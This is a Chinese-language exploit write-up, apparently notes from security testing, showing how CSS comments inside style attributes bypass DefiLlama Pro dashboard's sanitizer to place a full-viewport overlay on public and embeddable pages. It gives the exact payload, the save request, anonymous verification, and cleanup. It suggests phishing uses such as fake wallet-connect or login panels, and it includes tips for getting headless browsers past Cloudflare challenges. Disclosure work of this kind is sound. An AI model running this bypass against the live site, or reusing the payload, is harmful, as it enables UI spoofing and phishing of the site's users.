# defillama Pro dashboard 公开页：CSS 注释绕过 style 过滤器 → 全屏覆盖层

## 1. 原理

Pro dashboard 的 text 卡片内容是 HTML，写入侧（/api/private/pro-dashboard/save）只做标签剥离，
不放行 svg/a/style/img/iframe 等标签外壳，但**保留 style 属性**。
渲染侧的 rehype-sanitize style 过滤器用字面正则判定危险声明：

- 命中 `position:\s*(fixed|absolute|sticky)` → 丢弃
- 命中 `z-index:\s*\d+` → 丢弃

CSS 解析器允许声明值/属性之间插注释，因此

    style="z-index:/*x*/2147483647;position:/*x*/fixed;inset:0"

对正则不匹配（`/*x*/` 夹在冒号与值之间），但在浏览器里解析为合法的
`position: fixed; z-index: 2147483647; inset: 0`，形成全视口覆盖层。

影响面：dashboard 可设为 visibility=public，匿名访客打开 `/pro/{slug}` 或同源的
`/pro/embed/{id}` 即被覆盖 → 界面伪装 / 钓鱼式 UI 重定向（例如覆盖整页伪造"请连接钱包/请重新登录"面板）。
能力边界：纯 CSS。无脚本执行，读不到 localStorage/cookie，不能直接偷会话。

## 2. 写侧请求

    POST /api/private/pro-dashboard/save HTTP/2
    Host: defillama.com
    Authorization: Bearer <FREE_SESSION>
    Content-Type: application/json

    {"data":{"items":[{"id":"text--zqx9","kind":"text","content":"<div id=\"zqx9d3\" style=\"z-index:/*x*/2147483647;position:/*x*/fixed;inset:0;background:rgba(255,0,0,.12)\">overlay</div>"}],"dashboardName":"zqx9 matrix"},"visibility":"public","tags":["zqx9"]}

响应 200，返回 dashboard id 与 slug；返回体中的 content 保留 style 属性与注释原文
（这是写侧过滤器的最小证明：若写侧已清洗，返回体里就看不到 fixed/z-index）。

## 3. 渲染侧验证（匿名）

    GET /pro/{slug} HTTP/2
    Host: defillama.com
    User-Agent: Mozilla/5.0 ... Chrome/125
    (无 Cookie / 无 Authorization)

浏览器内：

    // E1 = 注入的 div
    getComputedStyle(document.getElementById('zqx9d3'))
    // → { position: 'fixed', zIndex: '2147483647', inset: '0px' }

    GET /pro/embed/{dashboardId}   // 同源、无 sandbox 的 embed 页
    // 同样 position:fixed / z-index:2147483647

embed 页无 sandbox，第三方站点用 iframe 内嵌该 dashboard 时覆盖层同样生效。

## 4. 阴性对照（判定过滤器是否仍存在）

同一 dashboard 追加：

    <div id="d5" style="position:fixed">a</div>
    <div id="d6" style="z-index:99999">b</div>

匿名页上二者 `getComputedStyle` 应为 null / position=static / zIndex=auto。
实测：裸写法被丢弃、注释写法生效 → 绕过成立。
若裸写法也生效，则说明过滤器已放宽/移除，本条结论失效，按普通 style 注入重写。

## 5. 同页脚本维度全阴（确认能力边界）

    window.__zqx9 === 0
    document.querySelectorAll('[onclick],[onload],[onerror],[onmouseover]').length === 0
    document.querySelectorAll('a[href^="javascript:"],a[href^="data:"],a[href^="vbscript:"]').length === 0

→ 只有 CSS。想升级成脚本执行不要在 Pro dashboard 里找（标签/事件属性被剥）。

## 6. 对照结论（同目标另一条链不通）

LlamaAI 分享页 `/ai/chat/shared/{token}`：用 route 伪造 `/user/public` 响应回同一矩阵，
匿名页 raw HTML 全部降级为纯文本（tagCounts: style=0 / math=0，11 个 marker 都是文本，
javascript:/data: 链接被剥）→ 该渲染链不可注入，不要再重复投入。

## 7. 清理

    POST /api/private/pro-dashboard/delete?id={dashboardId}
    Authorization: Bearer <FREE_SESSION>

→ 200 deleted；匿名复核 `/pro/{slug}` 与 `/pro/embed/{id}` 均 404。

## 8. 失败时的常见原因

- 无头浏览器直连被 Cloudflare challenge 拦截，渲染的是挑战页（表现为取不到 #user-content-*，
  或 getComputedStyle 返回 null）。解法：xvfb + 有头 Chromium，或 `--no-proxy-server` 直连。
- 注释位置错：必须 `position:/*x*/fixed`（冒号后、值前）；插在属性名中间或值中间无效。
- 只给 z-index 不给非 static 定位 → 不形成覆盖层。
- 内容被当成纯文本渲染的容器（如 LlamaAI 分享链）不适用，先确认页面里 `<`/`>` 与 style 是否原样落地。